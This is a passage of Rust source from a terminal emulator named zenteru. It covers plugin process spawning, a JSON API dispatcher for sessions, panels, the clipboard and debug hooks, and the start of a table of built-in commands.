                if p.extension().is_some_and(|x| x == "py") {
                    let name = p.file_stem().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default();
                    let dir = p.parent().unwrap().to_path_buf();
                    entries.push((name, p, dir));
                }
            }
        }
        let logs = platform::log_dir();
        let _ = std::fs::create_dir_all(&logs);
        let pythonpath = self.resources.join("python");
        for (name, entry, dir) in entries {
            use std::os::unix::fs::OpenOptionsExt;
            let log = std::fs::OpenOptions::new().write(true).create(true).truncate(true).mode(0o600).open(logs.join(log_file_name(&name)));
            let mut cmd = std::process::Command::new(&python);
            cmd.arg(&entry)
                .current_dir(&dir)
                .env("ZENTERU_API_SOCKET", &sock)
                .env("ZENTERU_COOKIE", &self.cookie)
                .env("ZENTERU_PLUGIN_DIR", &dir)
                .env("ZENTERU_TRANSIENT_DIR", &self.transient_dir)
                .env("PYTHONPATH", &pythonpath)
                .env("PYTHONUNBUFFERED", "1")
                // Never write bytecode into the (signed) app bundle.
                .env("PYTHONPYCACHEPREFIX", platform::cache_dir().join("pycache"))
                .stdin(std::process::Stdio::null());
            if let Ok(l) = log {
                if let Ok(l2) = l.try_clone() {
                    cmd.stdout(l).stderr(l2);
                }
            }
            match cmd.spawn() {
                Ok(c) => self.plugins.push((name, c)),
                Err(e) => eprintln!("zenteru: plugin {name}: {e}"),
            }
        }
    }

    pub fn shutdown(&mut self) {
        self.end_latin_only();
        for (_, c) in &mut self.plugins {
            let _ = c.kill();
            let _ = c.wait();
        }
        self.sessions.clear();
        let _ = std::fs::remove_dir_all(&self.run_dir);
        if let Some(api) = &self.api {
            api.remove_files();
        }
    }

    // ---- the API ------------------------------------------------------

    fn poll_api(&mut self) {
        let Some(api) = &self.api else { return };
        let incoming = api.poll();
        let any = !incoming.is_empty();
        if any {
            self.stirred = true;
            // Requests go by password mode (send_text, get_screen).
            let sids: Vec<String> = self.sessions.keys().cloned().collect();
            sids.iter().for_each(|sid| self.sync_password_mode(sid));
            // Registrations may have changed: the settings page shows them.
            self.windows.iter_mut().filter(|w| w.on_settings()).for_each(|w| w.dirty = true);
        }
        for inc in incoming {
            match inc {
                Incoming::Request { conn, id, method, params } => {
                    if method == "_registered" {
                        // Registered again, a title provider is a new one.
                        if params.get("kind").as_str() == Some("title_provider") {
                            self.title_providers = None;
                        }
                        crate::view::refresh_plugin_menu();
                        continue;
                    }
                    let r = self.handle(conn, &id, &method, &params);
                    if let Some(r) = r {
                        if let Some(api) = &self.api {
                            api.reply(conn, &id, r);
                        }
                    }
                }
                Incoming::Response { id, result, .. } => self.call_done(&id, result),
                Incoming::Closed(conn) => {
                    self.closing.retain(|c| c.0 != conn);
                    let gone: Vec<String> = self.panels.iter().filter(|(_, p)| p.conn == conn).map(|(k, _)| k.clone()).collect();
                    for pid in gone {
                        self.destroy_panel(&pid);
                    }
                    crate::view::refresh_plugin_menu();
                }
            }
        }
        if any {
            self.ask_titles();
            self.answer_closes();
        }
    }

    fn destroy_panel(&mut self, pid: &str) {
        if let Some(p) = self.panels.remove(pid) {
            if let Some(api) = &self.api {
                api.emit_to(p.conn, "panel", Json::obj().with("panel_id", pid).with("type", "closed"));
            }
            let wid = p.window_id.clone();
            if let Some(w) = self.win(&wid) {
                if w.panel.as_deref() == Some(pid) {
                    w.panel = None;
                    w.focus = Focus::Terminal;
                }
            }
            self.relayout(&wid);
        }
    }

    fn session_json(&self, sid: &str) -> Option<Json> {
        let s = self.sessions.get(sid)?;
        let t = s.s.term.lock().unwrap();
        let title = if s.title.is_empty() { s.s.job_name().unwrap_or_default() } else { s.title.clone() };
        Some(
            Json::obj()
                .with("session_id", sid)
                .with("title", title)
                .with("cols", t.cols)
                .with("rows", t.rows)
                .with("pid", s.s.pid())
                .with("cwd", t.prompt.cwd.clone())
                .with("tty", s.s.tty())
                .with("alt_screen", t.alt_screen())
                .with("password_mode", s.pwd.active),
        )
    }

    fn window_json(&self, w: &Win) -> Json {
        let (x, y, ww, hh) = w.handle.frame();
        let tabs: Vec<Json> = w
            .tabs
            .iter()
            .map(|t| {
                let title = t.title.clone().unwrap_or_else(|| match t.session() {
                    Some(sid) => self.sessions.get(sid).map(|s| s.provided.clone().unwrap_or_else(|| s.title.clone())).unwrap_or_default(),
                    None => "settings".to_string(),
                });
                Json::obj()
                    .with("tab_id", t.id.as_str())
                    .with("kind", if t.is_settings() { "settings" } else { "terminal" })
                    .with("title", title)
                    .with("current_session_id", t.session().map(String::from))
                    .with("sessions", Json::Arr(t.session().and_then(|sid| self.session_json(sid)).into_iter().collect()))
            })
            .collect();
        Json::obj()
            .with("window_id", w.id.as_str())
            .with("frame", Json::obj().with("x", x).with("y", y).with("w", ww).with("h", hh))
            .with("current_tab_id", w.tabs.get(w.active).map(|t| t.id.clone()))
            .with("tabs", Json::Arr(tabs))
    }

    fn handle(&mut self, conn: ConnId, id: &Json, method: &str, p: &Json) -> Option<Result<Json, (&'static str, String)>> {
        let sid = p.get("session_id").as_str().map(String::from);
        let need_session = |app: &App| -> Result<String, (&'static str, String)> {
            match &sid {
                Some(s) if app.sessions.contains_key(s) => Ok(s.clone()),
                Some(s) => Err(("not_found", format!("no session {s}"))),
                None => Err(("bad_request", "session_id required".into())),
            }
        };
        let ok = |v: Json| Some(Ok(v));
        let empty = || Some(Ok(Json::obj()));
        macro_rules! sess {
            () => {
                match need_session(self) {
                    Ok(s) => s,
                    Err(e) => return Some(Err(e)),
                }
            };
        }
        match method {
            "app.get" => {
                let cur = self.key_window.clone().or_else(|| self.windows.first().map(|w| w.id.clone()));
                let wins: Vec<Json> = self.windows.iter().map(|w| self.window_json(w)).collect();
                ok(Json::obj().with("current_window_id", cur).with("windows", Json::Arr(wins)))
            }
            "app.transient_dir" => ok(Json::obj().with("path", self.transient_dir.to_string_lossy().into_owned())),
            "window.create" => {
                let (w, t, s) = self.new_window(p.get("command").as_str(), p.get("cwd").as_str(), None);
                ok(Json::obj().with("window_id", w).with("tab_id", t).with("session_id", s))
            }
            "window.activate" => {
                let wid = p.get("window_id").as_str().unwrap_or("");
                match self.windows.iter().find(|w| w.id == wid) {
                    Some(w) => {
                        w.handle.focus();
                        empty()
                    }
                    None => Some(Err(("not_found", format!("no window {wid}")))),
                }
            }
            "tab.create" => {
                let wid = p.get("window_id").as_str().map(String::from).or_else(|| self.key_window.clone()).or_else(|| self.windows.first().map(|w| w.id.clone()));
                match wid {
                    Some(w) if self.win_index(&w).is_some() => {
                        let idx = p.get("index").as_i64().map(|i| i.max(0) as usize);
                        match self.new_tab(&w, p.get("command").as_str(), p.get("cwd").as_str(), idx) {
                            Some((t, s)) => ok(Json::obj().with("tab_id", t).with("session_id", s)),
                            None => Some(Err(("internal", "could not spawn".into()))),
                        }
                    }
                    _ => {
                        let (_, t, s) = self.new_window(p.get("command").as_str(), p.get("cwd").as_str(), None);
                        ok(Json::obj().with("tab_id", t).with("session_id", s))
                    }
                }
            }
            "tab.activate" | "tab.close" | "tab.move" | "tab.set_title" => {
                let tid = p.get("tab_id").as_str().unwrap_or("").to_string();
                if self.find_tab(&tid).is_none() {
                    return Some(Err(("not_found", format!("no tab {tid}"))));
                }
                match method {
                    "tab.activate" => self.activate_tab(&tid),
                    "tab.close" => return self.close_for(conn, id, &tid, p.get("force").as_bool().unwrap_or(false)),
                    "tab.set_title" => {
                        let (wi, ti) = self.find_tab(&tid).unwrap();
                        self.windows[wi].tabs[ti].title = p.get("title").as_str().map(String::from);
                        self.windows[wi].dirty = true;
                    }
                    _ => {
                        let idx = p.get("index").as_i64().unwrap_or(0).max(0) as usize;
                        let to = p.get("window_id").as_str().map(String::from);
                        match to.as_deref() {
                            Some("new") => self.move_tab(&tid, None, 0, None),
                            Some(w) if self.win_index(w).is_none() => return Some(Err(("not_found", format!("no window {w}")))),
                            Some(w) => self.move_tab(&tid, Some(w), idx, None),
                            None => {
                                let wid = self.windows[self.find_tab(&tid).unwrap().0].id.clone();
                                self.move_tab(&tid, Some(&wid), idx, None)
                            }
                        }
                    }
                }
                empty()
            }
            "session.get" => {
                let s = sess!();
                ok(self.session_json(&s).unwrap())
            }
            "session.send_text" => {
                let s = sess!();
                let text = p.get("text").as_str().unwrap_or("");
                let as_user = p.get("as_user").as_bool().unwrap_or(false);
                let sess = &self.sessions[&s];
                if sess.pwd.active && !as_user {
                    return Some(Err(("unsupported", "session is in password mode".into())));
                }
                sess.sending(text.as_bytes());
                if as_user {
                    sess.s.write(text.as_bytes());
                } else {
                    sess.s.write_as_plugin(text.as_bytes());
                }
                empty()
            }
            "session.inject" => {
                let s = sess!();
                let data = p.get("data").as_str().unwrap_or("").to_string();
                self.with_term(&s, |t| t.feed(data.as_bytes()));
                empty()
            }
            "session.get_screen" => {
                let s = sess!();
                let sess = &self.sessions[&s];
                let pw = sess.pwd.active;
                let t = sess.s.term.lock().unwrap();
                let base = t.screen_base();
                let first = p.get("first_line").as_i64().map(|v| (v.max(0) as u64).max(t.dropped)).unwrap_or(base);
                let count = p.get("count").as_i64().map(|v| v.clamp(0, 10_000) as u64).unwrap_or(t.rows as u64);
                let end = (first + count).min(t.abs_end());
                let cursor_abs = base + t.cursor.y as u64;
                let lines: Vec<Json> = (first..end)
                    .map(|l| {
                        let row = t.line(l);
                        line_json(&t, l)
                            .with("hard_eol", row.is_none_or(|r| !r.wrapped))
                            .with("password", pw && l == cursor_abs)
                    })
                    .collect();
                ok(Json::obj()
                    .with("cols", t.cols)
                    .with("rows", t.rows)
                    .with("cursor", Json::obj().with("x", t.cursor.x).with("y", t.cursor.y))
                    .with("first_line", first)
                    .with("alt_screen", t.alt_screen())
                    .with("lines", Json::Arr(lines)))
            }
            "session.resolve_line" => {
                let s = sess!();
                let Some(r) = p.get("ref").as_str().and_then(zenteru_term::lineref::LineRef::parse) else {
                    return Some(Err(("bad_request", "ref must be 0, -N or a line UUID".into())));
                };
                let t = self.sessions[&s].s.term.lock().unwrap();
                let hits = zenteru_term::lineref::resolve(&t, &r);
                let matches: Vec<Json> = hits.iter().map(|&l| line_json(&t, l)).collect();
                ok(Json::obj().with("ambiguous", matches.len() > 1).with("matches", Json::Arr(matches)))
            }
            "session.get_line_info" => {
                let s = sess!();
                let t = self.sessions[&s].s.term.lock().unwrap();
                ok(Json::obj()
                    .with("scrollback_lines", t.scrollback.len())
                    .with("rows", t.rows)
                    .with("cols", t.cols)
                    .with("first_visible_line", t.screen_base()))
            }
            "session.get_prompt" => {
                let s = sess!();
                let sess = &self.sessions[&s];
                let t = sess.s.term.lock().unwrap();
                let prompt_line = t.prompt.marks.last().and_then(|&m| t.line(m)).map(|r| r.text());
                ok(Json::obj()
                    .with("state", phase_name(t.prompt.phase))
                    .with("command", t.prompt.command.clone())
                    .with("cwd", t.prompt.cwd.clone())
                    .with("exit_status", t.prompt.exit_status.map(|v| v as i64))
                    .with("prompt_line", prompt_line))
            }
            "session.get_selection" => {
                let s = sess!();
                ok(Json::obj().with("text", self.selection_text(&s).unwrap_or_default()))
            }
            "session.activate" => {
                let s = sess!();
                let tid = self.sessions[&s].tab_id.clone();
                self.activate_tab(&tid);
                empty()
            }
            "session.close" => {
                let s = sess!();
                let tid = self.sessions[&s].tab_id.clone();
                self.close_for(conn, id, &tid, p.get("force").as_bool().unwrap_or(false))
            }
            "session.set_variable" => {
                let s = sess!();
                let name = p.get("name").as_str().unwrap_or("");
                if !name.starts_with("user.") {
                    return Some(Err(("bad_request", "only user.* variables are writable".into())));
                }
                let v = match p.get("value") {
                    Json::Str(x) => x.clone(),
                    other => other.to_string(),
                };
                self.sessions.get_mut(&s).unwrap().vars.insert(name.to_string(), v.clone());
                self.emit("variable", Some(&s), Json::obj().with("session_id", s.as_str()).with("name", name).with("value", v));
                empty()
            }
            "session.get_variable" => {
                let s = sess!();
                let name = p.get("name").as_str().unwrap_or("");
                let sess = &self.sessions[&s];
                let t = sess.s.term.lock().unwrap();
                let v: Json = match name {
                    "session.id" => s.as_str().into(),
                    "session.name" => sess.title.as_str().into(),
                    "session.cols" => t.cols.into(),
                    "session.rows" => t.rows.into(),
                    "session.pid" => sess.s.pid().into(),
                    "session.tty" => sess.s.tty().into(),
                    "session.path" => {
                        drop(t);
                        return ok(Json::obj().with("value", sess.s.cwd()));
                    }
                    "session.hostname" => std::env::var("HOST").ok().or_else(platform::hostname).into(),
                    "session.username" => std::env::var("USER").ok().into(),
                    "session.lastCommand" => sess.s.history.last().cloned().into(),
                    "session.jobName" => {
                        drop(t);
                        return ok(Json::obj().with("value", sess.s.job_name()));
                    }
                    n => sess.vars.get(n).cloned().into(),
                };
                ok(Json::obj().with("value", v))
            }
            "session.env.set" | "session.env.unset" => {
                let s = sess!();
                let name = p.get("name").as_str().unwrap_or("").to_string();
                let sess = self.sessions.get_mut(&s).unwrap();
                let r = if method == "session.env.set" {
                    sess.s.env_set(&name, p.get("value").as_str().unwrap_or(""))
                } else {
                    sess.s.env_unset(&name)
                };
                match r {
                    Ok(()) => empty(),
                    Err(e) => Some(Err(("bad_request", e.to_string()))),
                }
            }
            "session.env.list" => {
                let s = sess!();
                let names: Vec<Json> = self.sessions[&s].s.env_names().iter().map(|n| Json::from(n.as_str())).collect();
                ok(Json::obj().with("names", Json::Arr(names)))
            }
            "session.complete_shell" => {
                let s = sess!();
                let sess = &self.sessions[&s];
                // The query is typed into the pty. Only the shell's line
                // editor reads it as a query: a password prompt, ssh or a
                // REPL would take it as a line of input, Enter included.
                if sess.pwd.active || !sess.s.at_prompt() {
                    return Some(Err(("unsupported", "the shell is not at its prompt".into())));
                }
                // With an explicit line: ESC[9235~ b64(before);b64(after)\n
                // (IME_CONTRACT §11); else complete the shell's own buffer.
                match p.get("line").as_str() {
                    Some(line) => {
                        let cur = p.get("cursor").as_i64().unwrap_or(i64::MAX).max(0) as usize;
                        let gs = zenteru_text::seg::graphemes(line);
                        let cut = cur.min(gs.len());
                        let before: String = gs[..cut].concat();
                        let after: String = gs[cut..].concat();
                        let mut msg = b"\x1b[9235~".to_vec();
                        msg.extend(zenteru_term::base64::encode(before.as_bytes()).bytes());
                        msg.push(b';');
                        msg.extend(zenteru_term::base64::encode(after.as_bytes()).bytes());
                        msg.push(b'\n');
                        sess.s.write(&msg);
                    }
                    None => sess.s.write(b"\x1b[9234~"),
                }
                let ms = p.get("timeout_ms").as_i64().unwrap_or(800).clamp(50, 5000) as u64;
                self.shell_waiters.push(ShellWaiter { conn, req: id.clone(), session: s, deadline: Instant::now() + Duration::from_millis(ms) });
                None
            }
            "panel.create" => {
                let pid = self.id('p');
                let wid = p.get("window_id").as_str().map(String::from).or_else(|| self.key_window.clone()).or_else(|| self.windows.first().map(|w| w.id.clone()));
                let Some(wid) = wid else { return Some(Err(("not_found", "no window".into()))) };
                let modes: Vec<String> = p.get("modes").as_arr().iter().filter_map(|m| m.as_str().map(String::from)).collect();
                let mode = p.get("mode").as_str().map(String::from).or_else(|| modes.first().cloned()).unwrap_or_default();
                let pads: Vec<Pad> = match p.get("kind").as_str().unwrap_or("chat") {
                    "chat" => Vec::new(),
                    "scratchpad" => {
                        let given: Vec<Pad> = p
                            .get("pads")
                            .as_arr()
                            .iter()
                            .take(4)
                            .map(|d| Pad::new(d.get("label").as_str().unwrap_or(""), d.get("secret").as_bool().unwrap_or(false)))
                            .collect();
                        if given.is_empty() { vec![Pad::new("plaintext", false), Pad::new("secrets", true)] } else { given }
                    }
                    k => return Some(Err(("bad_request", format!("unknown panel kind {k:?} (chat, scratchpad)")))),
                };
                let input_secret = pads.first().is_some_and(|d| d.secret);
                self.panels.insert(
                    pid.clone(),
                    Panel {
                        id: pid.clone(),
                        conn,
                        title: p.get("title").as_str().unwrap_or("panel").to_string(),
                        window_id: wid.clone(),
                        messages: Vec::new(),
                        status: String::new(),
                        modes,
                        mode,
                        input: String::new(),
                        cursor: 0,
                        preedit: String::new(),
                        scroll: 0,
                        visible: false,
                        input_secret,
                        anchor: None,
                        pads,
                        pad: 0,
                        next_msg: 1,
                    },
                );
                ok(Json::obj().with("panel_id", pid))
            }
            m if m.starts_with("panel.") => {
                let pid = p.get("panel_id").as_str().unwrap_or("").to_string();
                // A panel answers to the connection that made it; for the
                // others it does not exist (the ids are p1, p2, …).
                if self.panels.get(&pid).is_none_or(|pan| pan.conn != conn) {
                    return Some(Err(("not_found", format!("no panel {pid}"))));
                }
                let wid = self.panels[&pid].window_id.clone();
                // Panels follow the focused window when shown.
                let target_wid = self.key_window.clone().filter(|k| self.win_index(k).is_some()).unwrap_or(wid.clone());
                let result = {
                    let pan = self.panels.get_mut(&pid).unwrap();
                    match m {
                        "panel.show" | "panel.hide" | "panel.toggle" => {
                            let show = match m {
                                "panel.show" => true,
                                "panel.hide" => false,
                                _ => !(pan.visible && pan.window_id == target_wid),
                            };
                            pan.visible = show;
                            if show {
                                pan.window_id = target_wid.clone();
                            }
                            Json::obj()
                        }
                        "panel.append" => {
                            let blocks = match crate::blocks::parse(p.get("blocks")) {
                                Ok(b) => b,
                                Err(e) => return Some(Err(("bad_request", e))),
                            };
                            let mid = pan.next_msg;
                            pan.next_msg += 1;
                            pan.messages.push(PanelMsg {
                                id: mid,
                                role: p.get("role").as_str().unwrap_or("assistant").to_string(),
                                text: p.get("text").as_str().unwrap_or("").to_string(),
                                actions: parse_actions(p.get("actions")),
                                blocks,
                            });
                            if pan.messages.len() > 2000 {
                                pan.messages.remove(0);
                            }
                            pan.scroll = 0;
                            Json::obj().with("message_id", mid)
                        }
                        "panel.update" => {
                            let mid = p.get("message_id").as_i64().unwrap_or(-1) as u64;
                            let blocks = if p.get("blocks").is_null() {
                                None
                            } else {
                                match crate::blocks::parse(p.get("blocks")) {
                                    Ok(b) => Some(b),
                                    Err(e) => return Some(Err(("bad_request", e))),
                                }
                            };
                            if let Some(msg) = pan.messages.iter_mut().find(|x| x.id == mid) {
                                if let Some(t) = p.get("text").as_str() {
                                    msg.text = t.to_string();
                                }
                                if let Some(b) = blocks {
                                    msg.blocks = b;
                                }
                                if !p.get("actions").is_null() {
                                    msg.actions = parse_actions(p.get("actions"));
                                }
                            }
                            Json::obj()
                        }
                        "panel.clear" => {
                            pan.messages.clear();
                            Json::obj()
                        }
                        "panel.set_status" => {
                            pan.status = p.get("text").as_str().unwrap_or("").to_string();
                            Json::obj()
                        }
                        "panel.set_mode" => {
                            pan.mode = p.get("mode").as_str().unwrap_or("").to_string();
                            Json::obj()
                        }
                        "panel.set_input" => {
                            if let Some(i) = p.get("pad").as_i64().filter(|_| pan.is_scratchpad()) {
                                if i < 0 || i as usize >= pan.pads.len() {
                                    return Some(Err(("bad_request", format!("no pad {i}"))));
                                }
                                pan.focus_pad(i as usize);
                            }
                            pan.input = p.get("text").as_str().unwrap_or("").to_string();
                            pan.cursor = pan.input.chars().count();
                            pan.anchor = None;
                            pan.input_secret = if pan.is_scratchpad() { pan.pads[pan.pad].secret } else { p.get("secret").as_bool().unwrap_or(false) };
                            Json::obj()
                        }
                        "panel.set_width" => Json::obj(),
                        "panel.destroy" => Json::obj(),
                        _ => return Some(Err(("unsupported", format!("unknown method {m}")))),
                    }
                };
                if m == "panel.destroy" {
                    self.destroy_panel(&pid);
                    return ok(result);
                }
                if m == "panel.set_width" {
                    match p.get("width").as_f64() {
                        Some(w) if w > 0.0 => {
                            self.set_panel_width(w);
                            return ok(Json::obj().with("width", self.panel_width_pt));
                        }
                        _ => return Some(Err(("bad_request", "width (points) required".into()))),
                    }
                }
                if matches!(m, "panel.show" | "panel.hide" | "panel.toggle") {
                    let visible = self.panels[&pid].visible;
                    // Detach from any window currently showing it.
                    for w in &mut self.windows {
                        if w.panel.as_deref() == Some(pid.as_str()) && (w.id != target_wid || !visible) {
                            w.panel = None;
                            w.focus = Focus::Terminal;
                        }
                    }
                    if visible {
                        if let Some(w) = self.win(&target_wid) {
                            w.panel = Some(pid.clone());
                            w.focus = Focus::Panel;
                        }
                    }
                    let ids: Vec<String> = self.windows.iter().map(|w| w.id.clone()).collect();
                    for i in ids {
                        self.relayout(&i);
                    }
                    if !visible {
                        self.emit_panel(&pid, Json::obj().with("type", "hidden"));
                    }
                }
                let wid_now = self.panels.get(&pid).map(|p| p.window_id.clone());
                if let Some(w) = wid_now.and_then(|w| self.win(&w)) {
                    w.dirty = true;
                }
                ok(result)
            }
            // Test hooks: drive zenteru's own keyboard path. Only with ZENTERU_DEBUG.
            "debug.type" | "debug.key" | "debug.flags" | "debug.state" | "debug.zoom" | "debug.pad_append" if std::env::var_os("ZENTERU_DEBUG").is_some() => {
                let wid = p.get("window_id").as_str().map(String::from).or_else(|| self.windows.first().map(|w| w.id.clone()));
                let Some(wid) = wid else { return Some(Err(("not_found", "no window".into()))) };
                match method {
                    "debug.type" => {
                        let t = p.get("text").as_str().unwrap_or("").to_string();
                        for g in zenteru_text::seg::graphemes(&t) {
                            self.insert_text(&wid, g);
                        }
                    }
                    "debug.flags" => {
                        // Raw modifierFlags, one change per call: the chords.
                        self.modifier_flags(&wid, p.get("flags").as_i64().unwrap_or(0).max(0) as u64);
                    }
                    "debug.pad_append" => {
                        let pid = self.windows.iter().find(|w| w.id == wid).and_then(|w| w.panel.clone());
                        if let Some(pid) = pid {
                            let pad = p.get("pad").as_i64().unwrap_or(0).max(0) as usize;
                            self.pad_append(&wid, &pid, pad, p.get("all").as_bool().unwrap_or(true));
                        }
                    }
                    "debug.zoom" => {
                        // Exactly what a title-bar double-click does: zoom
                        // while the app state is borrowed.
                        if let Some(w) = self.windows.iter().find(|w| w.id == wid) {
                            w.handle.window.zoom(None);
                        }
                    }
                    "debug.key" => {
                        let key = match p.get("key").as_str().unwrap_or("") {
                            "Enter" => Key::Enter,
                            "Escape" => Key::Escape,
                            "Backspace" => Key::Backspace,
                            "Tab" => Key::Tab,
                            "Up" => Key::Up,
                            "Down" => Key::Down,
                            other => Key::Text(other.to_string()),
                        };
                        let m = p.get("mods").as_str().unwrap_or("");
                        let mods = Mods { shift: m.contains("shift"), ctrl: m.contains("ctrl"), alt: m.contains("alt"), cmd: m.contains("cmd") };
                        let key = match key {
                            Key::Text(t) if t == "Left" => Key::Left,
                            Key::Text(t) if t == "Right" => Key::Right,
                            Key::Text(t) if t == "Delete" => Key::Delete,
                            other => other,
                        };
                        if !self.key_down(&wid, key.clone(), mods, false) {
                            if let Key::Text(t) = key {
                                self.insert_text(&wid, &t);
                            }
                        }
                    }
                    _ => {}
                }
                let w = self.windows.iter().find(|w| w.id == wid);
                let pal = w.and_then(|w| w.palette.as_ref());
                let panel = w.and_then(|w| w.panel.clone()).and_then(|id| self.panels.get(&id));
                ok(Json::obj()
                    .with("panel_w", w.map(|w| w.layout.panel_w))
                    .with("window_panel", w.and_then(|w| w.panel.clone()))
                    .with("panel_visible", w.and_then(|w| w.panel.clone()).and_then(|id| self.panels.get(&id)).map(|p| p.visible))
                    .with(
                        "notices",
                        Json::Arr(
                            w.map(|w| self.notices.shown(&w.id, w.tabs.get(w.active).map(|t| t.id.as_str())).map(|n| Json::from(n.text.as_str())).collect()).unwrap_or_default(),
                        ),
                    )
                    .with("said", self.notices.said(&wid))
                    .with("close_asking", self.close_guard.tab())
                    .with("quit_asking", self.close_guard.asking() == Some(&crate::close_guard::Question::Quit))
                    .with("window_asking", matches!(self.close_guard.asking(), Some(crate::close_guard::Question::Window(_))))
                    .with(
                        "script_asking",
                        match self.close_guard.asking() {
                            Some(crate::close_guard::Question::Script { plan, .. }) => plan.line.clone(),
                            _ => None,
                        },
                    )
                    // The question's button that goes ahead: where to click.
                    .with("asking_go", w.and_then(|w| w.hits.confirm.first()).map(|(_, r)| Json::Arr(r.iter().map(|v| Json::from(*v as f64)).collect())))
                    .with("settings_open", w.is_some_and(|w| w.on_settings()))
                    .with("panel_input", panel.map(|p| p.input.clone()))
                    .with("panel_selection", panel.and_then(|p| p.selected_text()))
                    .with(
                        "panel_pads",
                        Json::Arr(
                            panel
                                .map(|p| {
                                    (0..p.pads.len())
                                        .map(|i| {
                                            let (t, ..) = p.pad_view(i);
                                            let sel = p.pad_text(i, false);
                                            // Secret pads: lengths only, even here.
                                            let shown = |v: String| if p.pads[i].secret { Json::from(v.chars().count()) } else { Json::from(v) };
                                            Json::obj()
                                                .with("label", p.pads[i].label.as_str())
                                                .with("secret", p.pads[i].secret)
                                                .with("focused", i == p.pad)
                                                .with("text", shown(t.to_string()))
                                                .with("selection", sel.map(shown).unwrap_or(Json::Null))
                                        })
                                        .collect()
                                })
                                .unwrap_or_default(),
                        ),
                    )
                    .with("perf", {
                        // `perf_reset`: the longest waits start over.
                        if p.get("perf_reset").as_bool() == Some(true) {
                            (self.renderer.stats.drawable_max_ns, self.renderer.stats.wait_max_ns) = (0, 0);
                            crate::render::ON_GLASS[2].store(0, Ordering::Relaxed);
                        }
                        let s = &self.renderer.stats;
                        Json::obj()
                            .with("ticks", s.ticks)
                            .with("tick_ns", s.tick_ns)
                            .with("frames", s.frames)
                            .with("presented", s.presented)
                            .with("build_ns", s.build_ns)
                            .with("render_ns", s.render_ns)
                            .with("drawable_ns", s.drawable_ns)
                            .with("drawable_max_ns", s.drawable_max_ns)
                            .with("insts", s.insts)
                            .with("bytes", s.bytes)
                            .with("buffers", s.buffers)
                            .with("waits", s.waits)
                            .with("wait_ns", s.wait_ns)
                            .with("wait_max_ns", s.wait_max_ns)
                            .with("glass", crate::render::ON_GLASS[0].load(Ordering::Relaxed))
                            .with("glass_ns", crate::render::ON_GLASS[1].load(Ordering::Relaxed))
                            .with("glass_max_ns", crate::render::ON_GLASS[2].load(Ordering::Relaxed))
                    })
                    .with(
                        "tabs_asking",
                        match self.close_guard.asking() {
                            Some(crate::close_guard::Question::Tabs { tabs, .. }) => Some(tabs.len()),
                            _ => None,
                        },
                    )
                    .with("theme", self.theme.as_str())
                    .with("themes", Json::Arr(self.themes.all.iter().map(|t| Json::from(t.id.as_str())).collect()))
                    .with("glass", self.glass.as_str())
                    .with("tint", w.map(|w| w.shade.tint() as f64))
                    .with("behind", Json::Arr(w.map(|w| w.shade.behind().map(|b| b.map_or(Json::Null, |b| Json::from(b as f64))).collect()).unwrap_or_default()))
                    .with("commands_open", pal.is_some())
                    .with("commands_text", pal.map(|p| p.text.clone()))
                    .with("commands_message", pal.and_then(|p| p.message.clone())))
            }
            "ui.notify" => {
                platform::notify(p.get("title").as_str().unwrap_or(""), p.get("body").as_str().unwrap_or(""));
                empty()
            }
            "ui.alert" => {
                let buttons: Vec<String> = p.get("buttons").as_arr().iter().filter_map(|b| b.as_str().map(String::from)).collect();
                self.pending_alerts.push((
                    conn,
                    id.clone(),
                    p.get("title").as_str().unwrap_or("").to_string(),
                    p.get("body").as_str().unwrap_or("").to_string(),
                    buttons,
                ));
                None
            }
            "clipboard.get" => ok(Json::obj().with("text", platform::clipboard_text())),
            "clipboard.set" => {
                platform::set_clipboard_text(p.get("text").as_str().unwrap_or(""));
                empty()
            }
            "rpc.call" => {
                let handler = p.get("handler").as_str().unwrap_or("");
                let Some(api) = &self.api else { return Some(Err(("internal", "no api".into()))) };
                if let Some(b) = handler.strip_prefix("zenteru.") {
                    let wid = p.get("args").get("window_id").as_str().map(String::from).or_else(|| self.key_window.clone()).or_else(|| self.windows.first().map(|w| w.id.clone()));
                    if let Some(w) = wid {
                        let b = b.to_string();
                        self.builtin(&w, &b);
                    }
                    return empty();
                }
                match api.registration(handler) {
                    Some(reg) => {
                        let mut args = p.get("args").clone();
                        if args.is_null() {
                            args = Json::obj();
                        }
                        // Commands get the usual window/tab/session context.
                        if reg.kind == "command" && args.get("window_id").is_null() {
                            let w = self.key_window.clone().and_then(|k| self.windows.iter().find(|w| w.id == k)).or(self.windows.first());
                            if let Some(w) = w {
                                args.set("window_id", w.id.as_str());
                                args.set("tab_id", w.tabs.get(w.active).map(|t| t.id.clone()));
                                args.set("session_id", w.active_session().map(String::from));
                            }
                        }
                        let fid = api.call(reg.conn, handler, args);
                        self.calls.insert(fid, CallWait { kind: PendingCall::Relay { conn, id: id.clone() }, deadline: Instant::now() + Duration::from_secs(30) });
                        None
                    }
                    None => Some(Err(("not_found", format!("no handler {handler}")))),
                }
            }
            _ => Some(Err(("unsupported", format!("unknown method {method}")))),
        }
    }
}

/// (handler, title, name, shortcut). The name finds the command too, and
/// is what arguments follow (`volume 40`); the shortcut is shown beside it.
pub const BUILTIN_COMMANDS: &[(&str, &str, &str, &str)] = &[
    ("zenteru.new_tab", "new tab", "new-tab", "⌘T"),
    ("zenteru.new_window", "new window", "new-window", "⌘N"),
    ("zenteru.close_tab", "close tab", "close-tab", "⌘W"),
    ("zenteru.next_tab", "next tab", "next-tab", "⌘]"),
    ("zenteru.prev_tab", "previous tab", "prev-tab", "⌘["),
    ("zenteru.clear", "clear scrollback", "clear", "⌘K"),
    ("zenteru.trim", "trim spaces around the typed command", "trim", ""),
    ("zenteru.settings", "settings", "settings", "⌘,"),
    ("zenteru.command_chord", "⌘ + ⌘ and ⌥ + ⌘ open commands: on | off", "command-chord", ""),
    ("zenteru.option_to_agent", "left ⌥ + right ⌥ opens the agentic helper (on) or commands (off): on | off | set-helper NAME", "option-to-agent", ""),
    ("zenteru.bigger", "bigger text", "bigger", "⌘+"),
    ("zenteru.smaller", "smaller text", "smaller", "⌘-"),
    ("zenteru.reset_font", "reset text size", "reset-font", "⌘0"),
    ("zenteru.focus_panel", "focus side panel", "panel", "⌃`"),
    ("zenteru.sudo_auth", "set up touch id / yubikey for sudo…", "sudo-auth", ""),
    ("zenteru.info", "zenteru: info (ゼ splash)", "info", ""),
    ("zenteru.version", "zenteru: version", "version", ""),
    ("zenteru.zenteru", "zenteru", "zenteru", ""),
    ("zenteru.music", "music: focus what's playing (play, pause, mute, unmute, volume, next, prev)", "music", ""),
    ("zenteru.music_focus", "music: focus the window that's playing audio", "music-focus", ""),
